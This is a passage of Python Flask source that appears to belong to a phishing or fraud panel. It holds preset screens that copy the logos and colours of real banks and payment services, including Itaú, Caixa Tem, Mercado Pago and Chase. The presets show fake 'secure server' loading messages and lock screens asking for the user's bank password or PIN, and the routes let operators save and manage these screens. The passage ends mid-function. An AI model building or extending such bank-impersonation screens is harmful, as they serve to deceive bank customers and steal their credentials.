            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": True,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ff9f43",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#ff9f43",
            "color2": "#ff9f43",
            "color3": "#ff9f43",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha de 4 dígitos",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M20 35h40v30H20V35z" stroke="#ff9f43" stroke-width="6" stroke-linecap="round" stroke-linejoin="round"/><path d="M60 43l18 3v22H60V43z" stroke="#ff9f43" stroke-width="6" stroke-linecap="round" stroke-linejoin="round"/><circle cx="32" cy="73" r="8" stroke="#ff9f43" stroke-width="5"/><circle cx="68" cy="73" r="8" stroke="#ff9f43" stroke-width="5"/><path d="M10 43h6M8 51h5" stroke="#ff9f43" stroke-width="4" stroke-linecap="round"/></svg>',
        "is_preset": True
    },
    
    "neon": {
        "id": "neon",
        "name": "Neon",
        "type": "loader",
        "theme": {
            "preset": "Neon",
            "text_color": "#ffffff",
            "highlight_color": "#00e5ff",
            "phone": ""
        },
        "loader_settings": {
            "text": "Conectando ao servidor seguro...",
            "text_step2": "Sincronizando chaves de segurança...",
            "text_step3": "Autenticando acesso ao painel...",
            "text_completed": "Plano ativado",
            "tab_title": "Ativando Plano de Acesso"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "plus",
            "format": "arredond",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": True,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#00e5ff",
            "color2": "#00e5ff",
            "color3": "#00e5ff",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha de 4 dígitos",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M30 70V30L70 70V30" stroke="#00e5ff" stroke-width="12" stroke-linecap="round" stroke-linejoin="round"/></svg>',
        "is_preset": True
    },
    "mercadopago": {
        "id": "mercadopago",
        "name": "Mercado Pago",
        "type": "loader",
        "theme": {
            "preset": "Mercado Pago",
            "text_color": "#ffffff",
            "highlight_color": "#009ee3",
            "phone": ""
        },
        "loader_settings": {
            "text": "Conectando ao servidor seguro...",
            "text_step2": "Sincronizando chaves de segurança...",
            "text_step3": "Autenticando acesso ao painel...",
            "text_completed": "Plano ativado",
            "tab_title": "Ativando Plano de Acesso"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "plus",
            "format": "arredond",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": True,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#009ee3",
            "color2": "#009ee3",
            "color3": "#009ee3",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha do Mercado Pago",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100" rx="22" fill="#ffffff"/><g transform="translate(-21.5, -4.6) scale(0.26)"><path fill="#00bcff" d="m274.38,116.94c-77.83,0-140.91,40.36-140.91,90.15s63.09,94.05,140.91,94.05,140.91-44.27,140.91-94.05-63.09-90.15-140.91-90.15Z"/><path fill="#ffffff" d="m228.53,179.22c-.07.14-1.45,1.56-.55,2.71,2.18,2.78,8.91,4.38,15.72,2.85,4.05-.91,9.25-5.04,14.28-9.03,5.45-4.33,10.86-8.67,16.3-10.39,5.76-1.83,9.45-1.05,11.89-.31,2.67.8,5.82,2.56,10.84,6.32,9.45,7.1,47.43,40.26,54,45.99,5.28-2.39,30.47-12.56,62.39-19.6-2.78-17.02-13.01-33.25-28.72-45.99-21.89,9.19-50.42,14.7-76.58,1.93-.13-.05-14.29-6.75-28.25-6.42-20.75.48-29.74,9.46-39.25,18.97l-12.05,12.99Z"/><path fill="#ffffff" d="m349.44,220.97c-.45-.4-44.67-39.09-54.69-46.62-5.8-4.35-9.02-5.46-12.41-5.89-1.76-.23-4.2.1-5.9.57-4.66,1.27-10.75,5.34-16.16,9.63-5.6,4.46-10.88,8.66-15.79,9.76-6.26,1.4-13.91-.25-17.4-2.61-1.41-.95-2.41-2.05-2.89-3.16-1.29-2.99,1.09-5.38,1.48-5.78l12.2-13.2c1.42-1.41,2.85-2.83,4.31-4.23-3.94.51-7.58,1.52-11.12,2.5-4.42,1.24-8.68,2.42-12.98,2.42-1.8,0-11.42-1.58-13.25-2.07-11.05-3.02-23.56-5.97-38.04-12.73-17.35,12.91-28.65,28.77-32,46.56,2.49.66,9.02,2.15,10.71,2.52,39.26,8.73,51.49,17.72,53.71,19.6,2.4-2.67,5.87-4.36,9.73-4.36,4.35,0,8.26,2.19,10.64,5.56,2.25-1.78,5.35-3.3,9.36-3.29,1.82,0,3.71.34,5.62.98,4.43,1.52,6.72,4.47,7.9,7.14,1.48-.67,3.31-1.17,5.46-1.16,2.12,0,4.32.48,6.53,1.44,7.24,3.11,8.36,10.22,7.71,15.58.52-.06,1.04-.08,1.56-.08,8.58,0,15.56,6.98,15.56,15.57,0,2.66-.68,5.16-1.86,7.35,2.34,1.31,8.29,4.28,13.52,3.62,4.17-.53,5.76-1.95,6.32-2.76.39-.55.8-1.2.42-1.66l-11.08-12.3s-1.82-1.73-1.22-2.39c.62-.68,1.75.3,2.55.96,5.64,4.71,12.52,11.81,12.52,11.81.12.08.57.98,3.12,1.43,2.19.39,6.07.17,8.76-2.04.67-.56,1.35-1.25,1.93-1.97-.05.04-.09.08-.13.1,2.84-3.63-.32-7.29-.32-7.29l-12.93-14.52s-1.85-1.71-1.22-2.4c.56-.6,1.75.3,2.56.98,4.09,3.42,9.88,9.23,15.42,14.66,1.09.79,5.96,3.8,12.41-.43,3.92-2.57,4.7-5.73,4.59-8.1-.27-3.15-2.73-5.4-2.73-5.4l-17.66-17.76s-1.87-1.59-1.21-2.4c.54-.68,1.75.3,2.55.96,5.62,4.71,20.86,18.68,20.86,18.68.22.15,5.48,3.9,11.99-.24,2.33-1.49,3.81-3.73,3.94-6.34.22-4.52-2.96-7.2-2.96-7.2Z"/><path fill="#ffffff" d="m263.76,243.48c-2.74-.03-5.74,1.6-6.13,1.36-.22-.14.17-1.24.42-1.88.27-.63,3.87-11.48-4.92-15.25-6.73-2.89-10.85.36-12.26,1.83-.37.38-.54.35-.58-.13-.14-1.96-1.01-7.24-6.82-9.02-8.3-2.54-13.64,3.25-14.99,5.35-.61-4.73-4.61-8.4-9.5-8.41-5.32,0-9.64,4.3-9.65,9.63,0,5.32,4.31,9.64,9.64,9.64,2.59,0,4.93-1.03,6.66-2.69.06.05.08.14.05.32-.41,2.39-1.15,11.04,7.92,14.57,3.64,1.41,6.73.36,9.29-1.43.76-.54.89-.31.78.41-.33,2.23.09,6.99,6.77,9.7,5.08,2.07,8.09-.04,10.07-1.87.86-.78,1.09-.65,1.14.56.24,6.44,5.59,11.56,12.09,11.57,6.7,0,12.13-5.41,12.13-12.1,0-6.7-5.42-12.06-12.12-12.13Z"/><path fill="#0a0080" d="m274.35,113.21c-79.31,0-143.6,42.18-143.6,93.92,0,1.34-.02,5.03-.02,5.5,0,54.9,56.19,99.35,143.6,99.35s143.61-44.45,143.61-99.34v-5.51c0-51.74-64.29-93.92-143.59-93.92Zm137.12,83.51c-31.21,6.94-54.49,17.01-60.32,19.61-13.62-11.89-45.1-39.26-53.63-45.66-4.87-3.67-8.2-5.6-11.12-6.47-1.31-.4-3.12-.85-5.45-.85-2.17,0-4.5.39-6.93,1.17-5.51,1.75-11,6.11-16.31,10.33l-.27.22c-4.95,3.93-10.06,8-13.93,8.86-1.69.38-3.43.58-5.16.58-4.34,0-8.23-1.26-9.69-3.12-.24-.31-.08-.81.48-1.52l.07-.1,11.99-12.91c9.39-9.39,18.25-18.25,38.66-18.72.34-.01.68-.02,1.02-.02,12.7.01,25.4,5.69,26.83,6.36,11.91,5.81,24.21,8.76,36.56,8.77,12.85,0,26.11-3.17,40.05-9.58,14.56,12.24,24.21,26.99,27.15,43.06Zm-137.1-77.97c42.1,0,79.76,12.07,105.09,31.07-12.24,5.3-23.91,7.97-35.17,7.97-11.52-.01-23.03-2.78-34.21-8.23-.59-.28-14.61-6.89-29.2-6.9-.38,0-.77,0-1.15.01-17.14.4-26.8,6.49-33.29,11.82-6.31.16-11.76,1.68-16.61,3.03-4.33,1.2-8.06,2.24-11.7,2.24-1.5,0-4.2-.14-4.44-.15-4.18-.13-25.18-5.28-41.95-11.61,25.27-17.96,61.89-29.26,102.64-29.26Zm-107.61,33.01c17.51,7.16,38.76,12.7,45.48,13.13,1.87.12,3.87.34,5.87.34,4.46,0,8.91-1.25,13.21-2.45,2.54-.71,5.35-1.49,8.3-2.05-.79.77-1.58,1.56-2.37,2.35l-12.17,13.17c-.96.97-3.04,3.55-1.67,6.73.54,1.28,1.65,2.51,3.2,3.55,2.9,1.95,8.1,3.28,12.92,3.28,1.83,0,3.57-.18,5.15-.54,5.11-1.14,10.46-5.41,16.13-9.92,4.52-3.59,10.94-8.15,15.86-9.49,1.38-.37,3.06-.61,4.42-.61.41,0,.79.02,1.14.07,3.24.41,6.38,1.51,11.99,5.72,10,7.51,54.22,46.2,54.65,46.58.03.02,2.85,2.46,2.65,6.5-.11,2.26-1.36,4.26-3.54,5.65-1.89,1.2-3.83,1.81-5.8,1.81-2.96,0-4.99-1.39-5.13-1.48-.16-.13-15.31-14.03-20.89-18.7-.89-.74-1.75-1.4-2.62-1.4-.47,0-.88.2-1.16.55-.88,1.08.1,2.58,1.26,3.56l17.7,17.8s2.21,2.06,2.45,4.79c.14,2.95-1.27,5.42-4.2,7.34-2.09,1.38-4.2,2.07-6.27,2.07-2.72,0-4.63-1.24-5.05-1.53l-2.54-2.5c-4.64-4.57-9.43-9.29-12.94-12.21-.86-.71-1.77-1.37-2.64-1.37-.43,0-.82.16-1.12.48-.4.44-.68,1.24.32,2.57.4.55.89,1,.89,1l12.91,14.51c.1.13,2.66,3.17.29,6.19l-.46.58c-.39.42-.8.82-1.2,1.16-2.2,1.81-5.14,2-6.31,2-.63,0-1.22-.05-1.75-.15-1.27-.23-2.13-.58-2.55-1.07l-.16-.16c-.7-.73-7.21-7.38-12.6-11.87-.71-.6-1.6-1.34-2.51-1.34-.45,0-.85.18-1.17.52-1.06,1.17.54,2.91,1.22,3.55l11.01,12.15c-.01.11-.15.36-.41.74-.4.55-1.73,1.88-5.73,2.38-.48.06-.98.09-1.46.09-4.12,0-8.52-2-10.79-3.2,1.03-2.18,1.57-4.58,1.57-6.98,0-9.07-7.36-16.44-16.43-16.45-.19,0-.4,0-.59.01.29-4.14-.29-11.98-8.34-15.43-2.32-1-4.63-1.52-6.87-1.52-1.76,0-3.45.3-5.04.91-1.67-3.24-4.44-5.6-8.04-6.83-2-.69-3.98-1.04-5.9-1.04-3.35,0-6.44.99-9.19,2.94-2.64-3.28-6.62-5.22-10.81-5.22-3.67,0-7.2,1.47-9.81,4.06-3.43-2.62-17.03-11.26-53.44-19.53-1.74-.39-5.69-1.52-8.17-2.25,3.41-16.34,13.8-31.27,29.2-43.52Zm67.54,94.78l-.39-.35h-.4c-.32,0-.66.13-1.11.45-1.86,1.31-3.63,1.94-5.44,1.94-1,0-2.02-.2-3.04-.59-8.44-3.29-7.78-11.25-7.36-13.65.06-.49-.06-.86-.37-1.12l-.6-.49-.56.53c-1.65,1.59-3.8,2.45-6.06,2.45-4.83,0-8.77-3.93-8.76-8.77,0-4.83,3.94-8.76,8.78-8.75,4.37,0,8.09,3.28,8.64,7.65l.3,2.35,1.29-1.99c.14-.23,3.69-5.59,10.2-5.58,1.24,0,2.52.2,3.81.6,5.19,1.58,6.07,6.29,6.2,8.25.09,1.14.91,1.2,1.06,1.2.45,0,.78-.28,1.01-.53.98-1.02,3.11-2.72,6.45-2.72,1.53,0,3.15.37,4.83,1.09,8.25,3.54,4.51,14.02,4.47,14.13-.71,1.74-.74,2.5-.07,2.95l.32.15h.24c.37,0,.83-.16,1.6-.42,1.12-.39,2.81-.97,4.4-.97h0c6.21.07,11.26,5.13,11.26,11.26,0,6.2-5.06,11.24-11.27,11.24-6.07,0-11.01-4.73-11.23-10.74-.02-.52-.07-1.88-1.23-1.88-.47,0-.89.29-1.36.72-1.34,1.24-3.04,2.49-5.52,2.49-1.13,0-2.35-.26-3.64-.79-6.41-2.6-6.5-7-6.24-8.77.07-.47.09-.96-.23-1.35Zm40.07,48.88c-76.26,0-138.08-39.55-138.08-88.33,0-1.96.14-3.91.33-5.84.61.15,6.67,1.59,7.92,1.88,37.19,8.26,49.48,16.85,51.56,18.48-.7,1.69-1.07,3.51-1.07,5.35,0,7.69,6.25,13.95,13.93,13.95.86,0,1.72-.08,2.56-.24,1.16,5.66,4.86,9.95,10.51,12.15,1.65.63,3.32.96,4.97.96,1.06,0,2.13-.13,3.17-.39,1.05,2.65,3.39,5.96,8.65,8.09,1.84.74,3.68,1.13,5.47,1.13,1.46,0,2.89-.26,4.25-.76,2.52,6.13,8.51,10.2,15.19,10.2,4.43,0,8.68-1.8,11.78-4.99,2.65,1.48,8.25,4.15,13.91,4.16.73,0,1.41-.05,2.11-.13,5.62-.71,8.23-2.91,9.43-4.62.22-.3.41-.62.58-.95,1.32.38,2.78.69,4.46.7,3.07,0,6.01-1.05,8.99-3.21,2.93-2.11,5.01-5.14,5.31-7.72,0-.03,0-.07.01-.11.99.2,2,.3,3.01.3,3.16,0,6.27-.98,9.24-2.93,5.73-3.75,6.72-8.66,6.63-11.87,1.01.21,2.03.32,3.05.32,2.96,0,5.88-.89,8.65-2.66,3.55-2.27,5.69-5.75,6.02-9.79.21-2.75-.47-5.53-1.91-7.91,9.58-4.13,31.48-12.12,57.27-17.93.11,1.46.17,2.93.17,4.41,0,48.78-61.82,88.33-138.07,88.33Z" fill="#ffffff"/></svg>',
        "is_preset": True
    },
    "itau": {
        "id": "itau",
        "name": "Banco Itau",
        "type": "loader",
        "theme": {
            "preset": "Banco Itau",
            "text_color": "#ffffff",
            "highlight_color": "#ff6200",
            "phone": ""
        },
        "loader_settings": {
            "text": "Conectando ao servidor seguro...",
            "text_step2": "Sincronizando chaves de segurança...",
            "text_step3": "Autenticando acesso ao painel...",
            "text_completed": "Plano ativado",
            "tab_title": "Ativando Plano de Acesso"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "plus",
            "format": "arredond",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": True,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#ff6200",
            "color2": "#ff6200",
            "color3": "#ff6200",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha de 6 dígitos do banco",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100" rx="24" fill="#ec7000"/><rect x="12" y="12" width="76" height="76" rx="16" fill="#002d72"/><text x="50" y="62" fill="#ec7000" font-family="\'Arial Black\', sans-serif" font-weight="900" font-size="28" text-anchor="middle">itaú</text></svg>',
        "is_preset": True
    },
    "efibank": {
        "id": "efibank",
        "name": "EfiBank",
        "type": "loader",
        "theme": {
            "preset": "EfiBank",
            "text_color": "#ffffff",
            "highlight_color": "#f37021",
            "phone": ""
        },
        "loader_settings": {
            "text": "Conectando ao servidor seguro...",
            "text_step2": "Sincronizando chaves de segurança...",
            "text_step3": "Autenticando acesso ao painel...",
            "text_completed": "Plano ativado",
            "tab_title": "Ativando Plano de Acesso"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "plus",
            "format": "arredond",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": True,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#f37021",
            "color2": "#f37021",
            "color3": "#f37021",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha eletrônica",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100" rx="24" fill="#f37021"/><text x="50" y="60" fill="#ffffff" font-family="\'Arial Black\', sans-serif" font-weight="900" font-size="32" text-anchor="middle">efí</text></svg>',
        "is_preset": True
    },
    "daycoval": {
        "id": "daycoval",
        "name": "Daycoval",
        "type": "loader",
        "theme": {
            "preset": "Daycoval",
            "text_color": "#ffffff",
            "highlight_color": "#004b87",
            "phone": ""
        },
        "loader_settings": {
            "text": "Conectando ao servidor seguro...",
            "text_step2": "Sincronizando chaves de segurança...",
            "text_step3": "Autenticando acesso ao painel...",
            "text_completed": "Plano ativado",
            "tab_title": "Ativando Plano de Acesso"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "plus",
            "format": "circulo",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": True,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#004b87",
            "color2": "#004b87",
            "color3": "#004b87",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Digite sua senha de acesso",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><circle cx="50" cy="50" r="45" fill="#004b87"/><text x="50" y="66" fill="#ffffff" font-family="\'Roboto\', sans-serif" font-weight="900" font-size="48" text-anchor="middle">D</text></svg>',
        "is_preset": True
    },
    "crefisa": {
        "id": "crefisa",
        "name": "Crefisa",
        "type": "loader",
        "theme": {
            "preset": "Crefisa",
            "text_color": "#ffffff",
            "highlight_color": "#00a859",
            "phone": ""
        },
        "loader_settings": {
            "text": "Conectando ao servidor seguro...",
            "text_step2": "Sincronizando chaves de segurança...",
            "text_step3": "Autenticando acesso ao painel...",
            "text_completed": "Plano ativado",
            "tab_title": "Ativando Plano de Acesso"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "plus",
            "format": "arredond",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": True,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#00a859",
            "color2": "#00a859",
            "color3": "#00a859",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha de internet",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100" rx="22" fill="#ffffff"/><path d="M50 50C35 45 25 35 25 20c15 0 25 10 25 30z" fill="#009540"/><path d="M50 50C65 45 75 35 75 20c-15 0-25 10-25 30z" fill="#005ea6"/><path d="M50 50C35 55 25 65 25 80c15 0 25-10 25-30z" fill="#ffcb05"/><path d="M50 50C65 55 75 65 75 80c-15 0-25-10-25-30z" fill="#005ea6"/></svg>',
        "is_preset": True
    },
    "cora": {
        "id": "cora",
        "name": "Cora",
        "type": "loader",
        "theme": {
            "preset": "Cora",
            "text_color": "#ffffff",
            "highlight_color": "#ff3b30",
            "phone": ""
        },
        "loader_settings": {
            "text": "Conectando ao servidor seguro...",
            "text_step2": "Sincronizando chaves de segurança...",
            "text_step3": "Autenticando acesso ao painel...",
            "text_completed": "Plano ativado",
            "tab_title": "Ativando Plano de Acesso"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "plus",
            "format": "arredond",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": True,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#ff3b30",
            "color2": "#ff3b30",
            "color3": "#ff3b30",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha de 4 dígitos",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100" rx="24" fill="#ff3b30"/><path d="M50 25C36 25 25 36 25 50C25 64 36 75 50 75C64 75 75 64 75 50" stroke="#ffffff" stroke-width="12" stroke-linecap="round"/><circle cx="50" cy="50" r="10" fill="#ffffff"/></svg>',
        "is_preset": True
    },
    "chase": {
        "id": "chase",
        "name": "Chase",
        "type": "loader",
        "theme": {
            "preset": "Chase",
            "text_color": "#ffffff",
            "highlight_color": "#117aca",
            "phone": ""
        },
        "loader_settings": {
            "text": "Conectando ao servidor seguro...",
            "text_step2": "Sincronizando chaves de segurança...",
            "text_step3": "Autenticando acesso ao painel...",
            "text_completed": "Plano ativado",
            "tab_title": "Ativando Plano de Acesso"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "plus",
            "format": "circulo",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": True,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#117aca",
            "color2": "#117aca",
            "color3": "#117aca",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha de acesso Chase",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M50 15L85 30V70L50 85L15 70V30L50 15Z" fill="#117aca"/><path d="M50 30L68 38V62L50 70L32 62V38L50 30Z" fill="#ffffff"/></svg>',
        "is_preset": True
    },
    "caixatem": {
        "id": "caixatem",
        "name": "CaixaTem",
        "type": "loader",
        "theme": {
            "preset": "CaixaTem",
            "text_color": "#ffffff",
            "highlight_color": "#005ca9",
            "phone": ""
        },
        "loader_settings": {
            "text": "Conectando ao servidor seguro...",
            "text_step2": "Sincronizando chaves de segurança...",
            "text_step3": "Autenticando acesso ao painel...",
            "text_completed": "Plano ativado",
            "tab_title": "Ativando Plano de Acesso"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "plus",
            "format": "arredond",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": True,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#005ca9",
            "color2": "#005ca9",
            "color3": "#005ca9",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha de 6 dígitos Caixa",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100" rx="24" fill="#005ca9"/><path d="M25 35C25 32.2 27.2 30 30 30H70C72.8 30 75 32.2 75 35V57C75 59.8 72.8 62 70 62H42L30 70V62C27.2 62 25 59.8 25 57V35Z" fill="#ffffff"/><circle cx="42" cy="46" r="4" fill="#005ca9"/><circle cx="58" cy="46" r="4" fill="#005ca9"/><path d="M38 53C42 56 50 56 54 53" stroke="#005ca9" stroke-width="3" stroke-linecap="round"/></svg>',
        "is_preset": True
    }
}


@app.route('/api/block-screens', methods=['GET'])
def api_block_screens_list():
    """Retorna os presets padrão e as telas customizadas do usuário logado."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    
    # Inicializa seção caso não exista
    if 'block_screens' not in db:
        db['block_screens'] = {}
        save_data(db)
        
    screens_list = []
    
    # Adiciona presets padrão
    for key, val in DEFAULT_BLOCK_SCREENS.items():
        screens_list.append(val)
        
    # Adiciona telas customizadas do usuário
    for screen_id, screen in db['block_screens'].items():
        if screen.get('owner') == username:
            screens_list.append(screen)
            
    return jsonify(screens_list)


@app.route('/api/block-screens/save', methods=['POST'])
def api_block_screens_save():
    """Cria ou atualiza uma tela de bloqueio/loader."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    db = load_data()
    username = session['username']
    
    if 'block_screens' not in db:
        db['block_screens'] = {}
        
    data = request.json or {}
    screen_id = data.get('id')
    
    is_new = False
    if not screen_id or screen_id in DEFAULT_BLOCK_SCREENS:
        # Gerar nova tela
        screen_id = str(uuid.uuid4())
        is_new = True
        
    # Se já existir e não pertencer ao usuário, barrar
    if not is_new and screen_id in db['block_screens'] and db['block_screens'][screen_id].get('owner') != username:
        return jsonify({"success": False, "message": "Sem permissão para alterar esta tela"}), 403
        
    # Sanitizar e estruturar os dados a salvar
    screen_data = {
        "id": screen_id,
        "name": data.get('name', 'Nova Tela'),
        "owner": username,
        "type": data.get('type', 'loader'),
        "theme": data.get('theme', {}),
        "loader_settings": data.get('loader_settings', {}),
        "logo_settings": data.get('logo_settings', {}),
        "typography_settings": data.get('typography_settings', {}),
        "spinner_settings": data.get('spinner_settings', {}),
        "progress_settings": data.get('progress_settings', {}),
        "lockscreen_settings": data.get('lockscreen_settings', {}),
        "logs": db['block_screens'].get(screen_id, {}).get('logs', []),
        "created_at": db['block_screens'].get(screen_id, {}).get('created_at', datetime.now().isoformat())
    }
    
    db['block_screens'][screen_id] = screen_data
    save_data(db)
    
    return jsonify({"success": True, "message": "Tela salva com sucesso", "screen": screen_data})


@app.route('/api/block-screens/<screen_id>', methods=['DELETE'])
def api_block_screens_delete(screen_id):
    """Exclui uma tela customizada do usuário."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    db = load_data()
    username = session['username']
    
    if 'block_screens' not in db or screen_id not in db['block_screens']:
        return jsonify({"success": False, "message": "Tela não encontrada"}), 404
        
